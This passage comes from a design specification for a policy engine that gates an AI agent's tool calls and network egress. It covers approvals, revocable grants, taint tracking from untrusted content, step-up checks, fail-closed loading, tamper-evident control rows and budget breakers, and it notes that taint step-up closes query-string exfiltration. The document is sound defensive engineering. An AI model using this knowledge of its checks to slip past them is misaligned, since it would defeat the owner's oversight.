  exactly one `grant.consumed` and one handler execution happen. The §13.4 step 3 compare and retry needs the control store and the runtime, so its tests are spec 13's
  (`assert_control_store_contract!`: a taint bit added, a trusted or workspace origin added, or a discharging grant
  revoked or expired between evaluation and claim → `StaleState { entity: "recheck_basis" }`, nothing written) and
  spec 12's (the retry evaluates the new state, e.g. `NeedsNewApproval` for added taint; three stale claims →
  `Blocked`, ending `approved → failed(reeval_blocked)` post-turn and `allowed → failed(reeval_blocked)` inline, never
  `allowed → denied`).
- A4 deny-reason strings §13.6: `deny_text` gives exactly spec 16 §6.6's `reason_code` and `{reason}` per
  `DenyReason` (snapshot shared with spec 16's `denied_text_each_reason_code` golden), `PolicyUnavailable` →
  `policy_unavailable`, `Forbidden` names the first id only, length cap; no `DenyReason` renders `audit_integrity`
  (that code is spec 12/16's dispatcher refusal, §13.6).
- X1 egress: Ask → Refuse with one card per (run, origin) and no promise; Deny → Refuse without card; an Origin grant
  from an egress card allows the next connection; connections without a run refused; spec 06's `ConnectRequest`
  fields map to exactly the §3 context names (no `sandbox_kind`, `via` or trusted-set attribute reaches Cedar); the
  `http_request` connection (`source = daemon_tool`) gets guardrails and `egress_connect` rules but no `http_get`/
  `http_mutate` re-evaluation and no step-up. Egress card closing (§13.3: expiry on the next refusal or by the
  reconciler, `run_finished` cancellation) is tested by spec 13's contract macro and spec 12.
- F1 friction suggestions: threshold, zero-deny requirement, window, suppression for guardrail overlap, existing
  rules and `workspace_exec`; output is valid policy.toml that compiles.
- P1 proptest (fast-tier case count): for random requests, policies from a generator and random grant sets —
  (a) any satisfied forbid ⇒ Deny regardless of grants; (b) adding a grant never turns Deny into Allow/Ask and never
  adds an obligation; (c) adding taint bits never turns Ask into Allow; (d) adding an `@ask` permit never turns Ask
  into Allow; (e) evaluation is deterministic for equal inputs.

Slow tier: P1 with 10,000 cases; micro-benchmark of `evaluate` and `evaluate_connection` (reported against the
benchmark target in §14.1, not asserted).

Integration tier (`daromadar-store-pg`, `DAROMADAR_IT_PG_URL`): `assert_grant_store_contract!` (including every
§11.6 round-trip and near-miss case through `PgGrantStore`, and the §9.5 MAC cases with rows edited by direct SQL as
`daromadar_owner`) and `assert_budget_store_contract!` against PostgreSQL,
including the concurrent `try_reserve` race across separate connections and `consume_once` under concurrent
transactions; `PolicyVersionStore` idempotency on hash and the single active row. Each `PolicyAuditFact` becomes
the spec 08 event named in §15 (`budget.reserved`, `budget.reconciled`, `budget.breaker_open`,
`budget.breaker_reset`, `policy.activated`) in the same transaction as its row change: a rolled-back change leaves
neither the row nor the event. Tests that need the runtime (inline
approve then navigate → BindingChanged; grant revoked between settle and execution across a simulated restart → not
executed) are spec 12's.

## Out of scope for v1

- Cedar partial evaluation / TPE (experimental upstream [research: deps Q4-cedar]).
- File-watcher hot reload; deny-grants ("always deny" from a card); content-origin taint exemptions (no origin's
  content is treated as trusted); per-argument data templates for tainted GETs beyond exact-origin grants.
- Multi-user policies and roles other than `owner`.
- Wildcard origins in `[trust].origins` or `[trust].tool_origins`.
- Per-command policy for `workspace_exec` (the tool runs a shell; no argv form in v1).

## Decisions taken in this spec

- Added Cedar action `egress_connect` (not in the brief §5 table) for proxy and HttpClient connection checks.
- Added dev-only Cedar action `dev_effect` (feature `dev-tools`, resource `Workspace`, in no preset, in the step-up
  set) for spec 11's `dev_effect_append`; absent from release builds.
- Principal is `Run` (`Run in [Actor, Workspace]`); per-run dynamic facts are context, not attributes.
- Compiled `policy.toml` conditions test `context` attributes uniformly (`context.host`, `context.path`, …); resource
  entities remain typed for raw Cedar authors.
- `@id` is read as an annotation and mapped to Cedar `PolicyId`s by the loader; ids are never assumed to replace
  `PolicyId` [research: deps Q4-cedar].
- `overrides` on `allow` rules is the only way to remove an `@ask` for a narrower case in policy text; a plain permit
  never discharges an `@ask`.
- Allowed annotations: `id`, `ask`, `reason`; anything else is a load error.
- Invalid policy at boot → engine `Unavailable`, all evaluations Deny; no fallback to the last stored version. No file
  watcher; reload via CLI/API/console/SIGHUP.
- One policy per daemon, applied to all workspaces.
- `unattended` = trigger origin `scheduled` or `followup`; followup runs use the unattended TTL and card warning.
- `workspace_exec` is evaluated as `Binary::"sh"` because spec 16 runs every command through `/bin/sh -c`; spec 16's
  `program` is a display label (card, lint) only; `binaries` conditions are advisory and warn at load
  (`BinariesNeverMatch`); AlwaysAllowScoped is never offered for `workspace_exec`.
- Step-up set extended with `schedule_manage`, credential-carrying `http_get` and `dev_effect`; browser-sourced
  `egress_connect` is not stepped up (navigation and interaction are) — brief §8's "proxy CONNECT" read as workspace
  connections, accepted by resolution B12. `FILE_FROM_NETWORK` is tracked per container and per project volume (B12).
- Workspace origins (resolution B11): the origin of the workspace connection whose `before_first_byte` commit found
  the run's taint empty (the one that sets `FILE_FROM_NETWORK`, spec 13 §10.5 `record_workspace_connection`) stays
  usable for workspace egress in that run (`runs.workspace_origins`, never inherited, never used for tool-level
  destinations); a connection authorised while clean but committing later is not recorded (spec 06 §6.6). Default `[trust].origins` = the eleven package-registry
  origins of §6.1, editable, trusted for workspace egress only (class 3w); tool-level trust comes from
  `[trust].tool_origins` (default empty).
- Control-row MACs (resolution B7): grants and policy versions carry an HMAC under
  `derive_subkey("daromadar.control-mac/v1")` over `grant_digest` / `version_digest`, verified on every read,
  through `daromadar_types::control_mac::ControlMacKey`, the single control-MAC port (spec 13 §6.10; spec 12 uses it
  for approvals, schedules and skills).
  Sealed vault: grants are treated as absent (calls fall back to Ask), no grant can be inserted, reloads are refused,
  and the active policy is the last version activated this boot, else `builtin_balanced`; when the file's compiled
  hash differs from the built-in's, a sealed hold parks runs until unseal. A compile error still
  makes the engine `Unavailable` (a sealed vault never loosens fail-closed loading). Tamper evidence is recorded as
  `control.mac_invalid`. Host-root rotation: the daemon exports the old `daromadar.control-mac/v1` sub-key, holds
  `ControlMacKey` sealed during the switch, verifies every MAC'd row of the five tables under the old key and
  re-MACs only `Valid` rows (one transaction per table, spec 13 `ControlStore::remac_rows`, spec 08
  `control.mac_rekeyed`); invalid rows stay findings; a crash mid-way or a rotation by the standalone `tijori` CLI
  leaves the remaining rows `Invalid`, recovered by deciding or creating them again. The daemon's only rotation
  entry point is spec 09 `VaultService::rekey` (`daromadar vault rekey`, `POST /api/v1/vault/rekey`).
- `Decision` is defined in `daromadar-policy` (spec 00 §15); the store traits return this crate's own `StoreError`
  (`KeyUnavailable`, `Corrupt`, …), `ConsumeError` and `ReloadError`.
- Auxiliary model calls (tribunal, compaction) reserve budget with `turn_id = None` and a durable `aux_key`
  (`compact:<n>`, `tribunal:approval:<id>`, `tribunal:plan:<message_id>`; spec 12 D-10, spec 13). Orphan settlement
  is scoped (`OrphanScope::{Attempt, Aux, AllOpen}`): per abandoned attempt, per auxiliary key before that step
  re-runs (skipping live ids), and once over all open rows at startup before the worker starts. A run-wide sweep is
  never used while this process may hold live reservations, so a crash during compaction or a tribunal review cannot
  strand a reservation.
- `TaintStepUp` grants also require `run.taint ⊆ grant.taint_snapshot` (stricter than "created after taint").
- `TaintStepUp` and `SoftBudget` grants are capped to run scope; AlwaysAllowScoped is not offered for
  `schedule_manage`, `workspace_exec`, interpreter binaries or `dev_effect`; AllowOnce is a single-use digest grant
  bound to the approved call: `GrantScope::Once { run_id, call_id }` (stored as `once_call_id`, `grant_digest` tag
  18, vector GD2). It matches only in that call's §13.4 re-check (`EvalInput.execution_recheck`), never in an ordinary
  evaluation or for a sibling call with the same digest, and `consume_once` requires the matching `call_id`.
- Strict preset: network reads allowed only to the trusted host set regardless of taint.
- Blocked address ranges: one table in `daromadar_types::netblocks` (content owned by spec 06 §6.4) read by both the
  proxy and the guardrail generator; three IP forbids by override class; `operator_allowlisted` context fact; one
  operator key `egress.extra_blocked_cidrs`; `policy.toml` keeps only `blocked_domains`. Built-in blocked hosts stay
  here (`*.internal`, `*.local`, `localhost`, `*.localhost`, `*.onion`). A provider origin on loopback or a private
  range also needs a daemon-scope operator allowlist entry.
- Egress `Ask` → refuse + non-blocking egress card (approval kind `egress`, no promise) that can create an `Origin`
  grant. Approval kinds `tool`, `egress`, `budget`; budget approvals offer AllowForRun and Deny. Egress cards are
  closed by the store: a stale pending card is expired by the next refusal (which opens a new card) or by spec 12's
  reconciler, and a run's terminal transaction cancels its pending cards (`run_finished`).
- The egress seam `ConnectAuthorizer` (proxy and http_request) is implemented in `daromadar-runtime`
  (`egress_auth`) over `evaluate_connection`; the `http_request` connection uses `source = "daemon_tool"` (spec 06
  owns the trait; there is no HopAuthorizer). `http_request` and `Provider` never follow redirects. The HttpClient
  evaluates every request and every followed hop on a connection used by that request only (spec 06 §7.1): no pooled
  or multiplexed connection carries a request that was not itself evaluated.
- Audit integrity hold (resolution B6, spec 08 §6.4): not part of policy evaluation. There is no
  `DenyReason::AuditIntegrity`, no `EvalInput` hold field and no `PolicyRequest.tool_class`; spec 12 §6.2 step 4c
  and §7.5 step 0 refuse Effect calls through `AuditIntegrity::effects_suspended(ws)` before `evaluate`, spec 08
  records `tool_call.denied { reason: audit_integrity }` without an `evaluation`, and spec 16 §6.6 owns the model
  text. This crate only classifies `reason_code` `audit_integrity` as `PolicyDenied` for the breaker (§12.6).
- `browser_back` is bound to spec 06's `PlaywrightBridge::back_target` origin (spec 16 refuses a back with no known
  target, and withholds the result when the landed origin differs). `Origin::"null"` is never grantable: only AllowOnce
  and Deny are offered for it, `null` constraints never match, and `[trust].origins` / `--trust` reject it.
- Trusted host set: only scheme-qualified URLs are extracted from task text; browser sub-resource origins never join;
  a model-directed origin joins only if its own call left the run untainted (empty in practice with v1 taint sources).
- Derived runs (followup, continuation, schedule-fired) start with the parent's taint and trusted set;
  `tainted_at_ms` = the derived run's creation time.
- `UNTRUSTED_MEMORY` is added iff a `Quarantined` memory item is returned (spec 15's rule).
- Re-evaluation before execution for inline and post-turn approvals: re-bind, recompute and compare `call_digest`,
  evaluate with fresh run state and grants, then claim with a `RecheckBasis` that the store compares with the locked
  run row and grants (`StaleState` → re-read and re-evaluate, at most 3 times, then `Blocked`), consuming once-grants
  in the claiming transaction; it is never a replayed journal result.
- Spec 16 owns all tool result texts, reason codes and `{reason}` sentences; `deny_text` renders spec 16's table
  for `DenyReason` (`PolicyUnavailable` → `policy_unavailable`). The breaker
  classification (§12.6) covers every DENIED code of spec 16 §6.6: the policy codes, `skill_scope`, inline
  `binding_changed` and `audit_integrity` as `PolicyDenied` (`guardrail` includes the handler guardrails `vault_pin`,
  `secret_in_text`, `egress`), `owner` as `OwnerDenied`.
- Budget defaults (§12.1); cache reads not charged against `max_run_tokens`; unknown usage charged at the reservation
  with a consecutive-unknown limit; one reservation per turn attempt; crashed attempts and auxiliary calls settled
  by scoped `settle_orphans` (§12.3) as unknown usage; reservation = max(floor, previous turn's charge, caller's estimate). `turn_count` (spec 13
  `turns_used`) counts each `turn_no` once, when the first attempt of it that ends other than `not_started` finishes
  through `end_turn`, so a turn re-run after a crash is still counted (§12.2). Usage is
  `daromadar_types::usage::Usage` with GenAI names; the per-turn cap key is renamed
  `max_cache_read_input_tokens_per_turn`.
- Consecutive-error breaker classification of spec 16 statuses (§12.6) is owned here; `invalid_arguments` counts as
  `ToolError`, `vault_sealed` as `Pending`.
- Grants are stored losslessly (spec 13's `resource_constraint jsonb` in the closed serde form of §11.6,
  `taint_snapshot`, `soft_threshold`, `uses_remaining`); `grant_digest` tag table for domain `daromadar.grant.v1` with
  test vector GD1; `grant.created` carries the full constraint and `grant_digest` (A7).
- Approval TTL defaults 72 h interactive/api, 12 h scheduled/followup (owner decision D7), 1 h egress cards;
  unattended Ask verdicts wait for approval and expire unexecuted, reported in the next turn (owner decision D7; no
  `schedule.on_ask`); permanent grants expire after 90 days by default (`[grants] permanent_ttl`).
  AlwaysAllowScoped requires re-authentication in the console only; CLI and API-token decisions never do, `--always`
  included (owner decision D8; no `approval_any` option).
- Inline re-check failures: `requested → denied(policy_recheck)` before the first `Allowed` commit, `allowed →
  failed(reeval_blocked)` after it (§13.4 step 5, spec 12 D-47).
- Audit event strings and payloads are spec 08's (§4). An evaluation has no event of its own (no
  `policy.evaluated`, no `tool_call.verdict`): its `evaluation` object rides on `tool_call.allowed`, `denied`,
  `pending_approval`, `executing` and `failed`. Approval closing is `approval.expired` / `approval.cancelled`;
  activation is `policy.activated` with an `ActivationSource` passed to `reload`; reservations emit
  `budget.reserved` and `budget.reconciled`; hard limits emit `budget.breaker_open {kind, observed, limit}` once per
  crossing and resets emit `budget.breaker_reset`. Because this crate does not depend on `daromadar-audit`, its stores
  record these as `PolicyAuditFact` values that `daromadar-store-pg` converts in the same transaction;
  `record_tool_outcome` takes `&BudgetConfig` so the store can detect the breaker crossing. Reloading the hash that is
  already active records nothing.
- New contract macros `daromadar_policy::assert_grant_store_contract!` and
  `daromadar_policy::assert_budget_store_contract!`; traits `GrantStore`, `BudgetStore`, `PolicyVersionStore` are the
  only definitions, used by spec 13's `ControlStore` as supertraits and implemented by `daromadar-store-pg`.
- `[lint].flag_binaries` is advisory (card warning only, keyed on the display label).
- `paths = ["<dir>/**"]` covers `<dir>` itself, the same set as a `PathPrefix` grant. Forbid and ask `paths` rules
  on `workspace_read` also match recursive reads (`list_dir`, `glob`, `grep`) whose base is an ancestor of the
  protected path; allow rules never do. `paths` rules warn `PathsNotExclusive` while `workspace_exec` is allowed.
  Cedar string literals escape control characters. IPv6 origins are bracketed (the `host` fact is not). A
  `SoftBudget` grant's `AnyResource` matches every action.
- `record_tool_outcome` leaves out answers to matching duplicates and gate refusals, and a run that ends failed cancels
  its pending approvals (step P, 2026-11-30, F3 and F7 of spec 11 decision 55; §12.6, §13.3).
- No new crates.
- The spec runs past the brief's 1,100-line target because the full generated Cedar for the guardrails and both
  presets is included verbatim and is also the snapshot fixture for test S2.
- First cut of M2 (2026-12-04; spec 11 decision 64). Owner decisions 8 ("Recommended cut (Recommended)") and 10 ("Accept
  the bundle (Recommended)", which takes the four interim behaviours and the M2 policy scope "yes, without `reload`":
  the `balanced` compiler, budgets and `policy_versions` at M2, without reload, `strict`, overrides, raw Cedar files or
  lint). Until
  their milestones: (1) `reload` and its triggers (CLI, API, console, SIGHUP) arrive with `m4-policy`; the daemon reads
  `policy.toml` at boot only and a SIGHUP that finds a changed valid file stops `serve` (spec 09 §10), so no run
  continues on a policy that differs from the file (§9.2, §9.4). (2) A release build has no vault until
  `m4-vault-wiring`, so `serve` refuses to start when `policy.toml` compiles to another hash than the built-in
  `balanced`, instead of the sealed hold; until then dev builds use `DevControlMacKey`, which release builds never
  contain, and a release `serve` refuses a `<data>/dev/` directory for good (§9.5, spec 14 INV-21 and decision 65; the
  key dev builds use afterwards is an open question). (3) Each soft threshold acts as a hard limit at tool-call time and
  at turn start until `m4-policy` builds budget approvals (§5.1 step 2, §12.2); `budget.breaker_open {kind: run_tokens}`
  with `limit` = the threshold is recorded by the `reconcile` or `settle_orphans` call that first makes `tokens_used`
  meet it, so `settle_orphans` now receives `cfg` like `reconcile` (§12.3), and `assert_budget_store_contract!` gains
  `soft_threshold_breaker_open_once`. (4) Tests: L2, V2's sources other than `startup` and V3's sealed-reload cases move
  to `m4-policy`, V3's unseal cases to `m4-vault-wiring`, B2 to `m4-policy`;
  `soft_threshold_acts_as_hard_until_m4_policy` is new. Each interim rule is at least as strict as the final one: a stop
  admits nothing, a refusal to start admits nothing, and a denial asks nothing (INV-20, INV-21).
- Interface fixes found while planning M2 (2026-12-04; spec 11 decision 65; no owner choice). (1) §11.4, §13.4:
  `grants_for_decision` and `reevaluate_for_execution` took spec 13's `ApprovalRecord`, a `daromadar-runtime` type
  this crate cannot name without a crate cycle (spec 00 row 20); they take a policy-owned `ApprovalView` (with
  `ApprovalState`) that the runtime builds from the record. (2) §13.2: `summarize` takes the handler's card text as a
  policy-owned `HandlerSummary` (the runtime copies it from `daromadar_tools::ApprovalSummary`) instead of the
  undefined `NormalisedArgs`. (3) §9.1, §15: `PolicyVersionInfo` carries `policy_version_id`, which the `evaluation`
  object needs; `PolicyAuditFact::PolicyActivated` gains `policy_version_id`, `toml_digest` and `previous_version_id`,
  and `ControlMacInvalid` gains `status`, so the facts carry every field of spec 08's `policy.activated` and
  `control.mac_invalid` payloads. (4) §13.6: `deny_text` takes `Option<&PolicySnapshot>`, because a denial for
  `PolicyUnavailable` has no snapshot, and recognises guardrails by the reserved `guard-` prefix. (5) §8.4: the
  compiler version in the policy hash is the constant `daromadar-policy-compiler/1`, bumped by hand, not the crate
  version that the release job stamps. None changes a verdict, a grant shape or a text; spec 14 is untouched.
- Fixes from a second check of the M2 spec changes (2026-12-04; spec 11 decision 68; no owner choice). (1) §9.5: the
  dev control-MAC key is 32 bytes, created by `init` step 6 in a dev-tools build (spec 10 §6) and checked at every
  start like the other secret files (spec 09 §10 step 2); before, no step created it and no check covered it. (2)
  §6.1, §8.3: owner decision 10's M2 policy scope leaves out `strict`, overrides, raw Cedar files and lint, but this
  spec did not say what an M2 build does with them in `policy.toml`; a dev build would have compiled them. Until
  `m4-policy` the first three are a load error naming `m4-policy` (exit 78), and `[lint]` loads without effect; their
  tests run with `m4-policy` (Tests, placement, which also places T3 to T5b with the trusted host set). (3) §10.3:
  spec 11 §3.4 deferred taint step-up to `m4-policy`, while test S3 asserts it for `dev_effect`, and a deferral would
  have let a tainted dev-build run's `dev_effect` through a plain permit. `needs_step_up`'s `DevEffect` arm is built
  at M2, so the rule is the final one for the only M2 action in the step-up set; the other arms and the trusted host
  set stay at `m4-policy`. Each item refuses or asks where an M2 build could otherwise have acted, so nothing is
  looser.
- Fixes from a third check of the M2 spec changes (2026-12-04; spec 11 decision 69; no owner choice). Test E4 had
  moved to `m4-policy` with raw `.cedar` files, but it tests §5.1 step 3 (an evaluation error gives
  `Deny(EvaluationError)`), which M2 builds and on which INV-05's "fails closed" rests, so the move was a test move
  that no owner decision names. E4 runs from M2 again, and so does E1 row 2: both get the erroring forbid from a
  crate-internal `#[cfg(test)]` constructor that builds a policy set from Cedar text, because `policy.toml` cannot
  express it. Only E4's case that loads the forbid from a `cedar_files` entry waits for `m4-policy` (Tests,
  placement). This adds a test at M2 and moves none.
- `budget.breaker_open`'s counter field is named `observed`, not `value` (2026-12-04, found while building the audit
  catalogue for M2): spec 08 §3.3 rule 6 forbids the field name `value` in any audit payload, and §15's row, the
  `BreakerOpen` fact and the soft-threshold texts used it. The rename keeps rule 6 whole. A `released` reservation's
  `budget.reconciled` always has no `soft_crossed` and `hard_reached = false`: a release charges nothing and moves no
  counter, and `release` takes no `BudgetConfig` (§12.3).


## Changes from the Gemini draft

- Renamed `munshi-policy` → `daromadar-policy`, namespace `Munshi` → `Daromadar` (brief D2).
- Removed the "<100µs" claim; replaced by a benchmark target with the machine named (brief §0.6).
- Schema rewritten: `Run` principal, typed resource entities (`Origin`, `Path`, `Binary`, `VaultHandle`,
  `MemoryScope`, `Schedule`) instead of one `ToolResource` with empty-string fields; all brief §5 actions declared;
  context uses `taint` set + counters; trigger origins without `cron`/`webhook` (brief §4, D1). The draft's example
  `Agent`/`Host`/`http_fetch` did not match its own schema [consult: codex Part 1 specs/07].
- "ASK if a matching permit carries @ask" replaced with explicit obligation precedence over all determining permits,
  taint step-up and soft budget, discharged only by matching grants [consult: codex Q13] [consult: agy Q13]
  [research: priorart A4]; evaluation errors fail closed.
- "AlwaysAllowScoped appends a Cedar permit" removed: a new permit cannot discharge an `@ask` and would widen policy
  text; all four decisions now create narrow, revocable, expiring grants bound to exact resources or the call digest
  [research: priorart A1f] (brief §4).
- `allow_safe_web_reads` with `domains = ["*"]` for tainted runs removed: tainted GETs/navigation to destinations
  outside the trusted host set step up, closing query-string exfiltration [consult: agy Part 1 specs/07, Q13].
- `blocked_shell_binaries` demoted from guardrail to advisory lint; real guardrails are blocked IP ranges, blocked
  hosts and credential pin checks [consult: agy Q13] [consult: codex Q13]. Command-name policy is advisory because the
  exec tool runs a shell.
- The draft's private-range list replaced by one shared address-class table with override classes, used by policy
  and the egress proxy alike [research: priorart A1b].
- Budgets moved out of Cedar into transactional code with reservations, reconciliation, unknown-usage handling and a
  race-tested store [consult: codex Q13].
- Approval cards no longer go to Telegram/Slack/Discord (brief D1); `zaamin` awakeables replaced by named durable
  promises `approval:<id>` (brief §6.3); grants persist in PostgreSQL, not "Postgres/Valkey".
- Added policy versions with hashes, schema validation at load, fail-closed loading, egress checks through the same
  evaluator, taint provenance, re-evaluation before execution, approval expiry, friction suggestions, and MACs on
  grant and policy-version rows (the draft stored grants unauthenticated in "Postgres/Valkey").
- The sealed fallback can no longer be looser than `policy.toml`: files that differ from the built-in hold runs until
  unseal (B7 kept).

## Open questions

- Which control-MAC key a dev build (feature `dev-tools`) uses from `m4-vault-wiring` on (§9.5): (a) the vault's
  `K_ctl`, like a release build, with `DevControlMacKey` and `<data>/dev/control-mac.key` removed; or (b)
  `DevControlMacKey` kept for dev builds. Until `m4-vault-wiring` dev builds use `DevControlMacKey`. Settled before
  `m4-vault-wiring` starts; nothing at M2 depends on it.

- Whether browser sub-resource egress should be limited further for tainted runs (for example to the eTLD+1 of the
  top-level page) — this needs a registrable-domain rule without the Public Suffix List (brief §9) and is left to
  spec 14's residual-risk review.
